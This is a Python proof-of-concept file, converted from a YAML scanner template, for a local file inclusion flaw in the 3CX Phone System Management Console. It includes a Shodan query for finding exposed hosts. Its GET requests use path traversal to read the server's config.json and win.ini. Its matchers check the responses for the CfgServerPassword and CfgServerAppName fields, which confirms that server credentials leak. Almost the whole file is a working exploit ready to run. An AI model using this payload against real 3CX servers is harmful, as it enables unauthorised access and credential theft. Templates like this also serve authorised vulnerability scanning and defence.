# -*- coding: utf-8 -*-
# POC: 3CX Management Console - Local File Inclusion  [severity: high]
# 源文件: 3cx-management-console-1.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '3cx-management-console',
 'info': {'name': '3CX Management Console - Local File Inclusion',
          'author': 'random-robbie',
          'severity': 'high',
          'description': '3CX Management Console is vulnerable to local file inclusion.',
          'reference': ['https://medium.com/@frycos/pwning-3cx-phone-management-backends-from-the-internet-d0096339dd88'],
          'classification': {'cvss-metrics': 'CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
                             'cvss-score': 7.5,
                             'cwe-id': 'CWE-22'},
          'metadata': {'shoda-query': 'http.title:"3CX Phone System Management Console"'},
          'tags': '3cx,lfi,voip'},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/Electron/download/windows/..\\..\\..\\Http\\webroot\\config.json',
                        '{{BaseURL}}/Electron/download/windows/\\windows\\win.ini'],
               'stop-at-first-match': True,
               'matchers-condition': 'or',
               'matchers': [{'type': 'word',
                             'part': 'body',
                             'words': ['CfgServerPassword', 'CfgServerAppName'],
                             'condition': 'and'},
                            {'type': 'word',
                             'words': ['bit app support', 'fonts', 'extensions'],
                             'condition': 'and'}]}]}
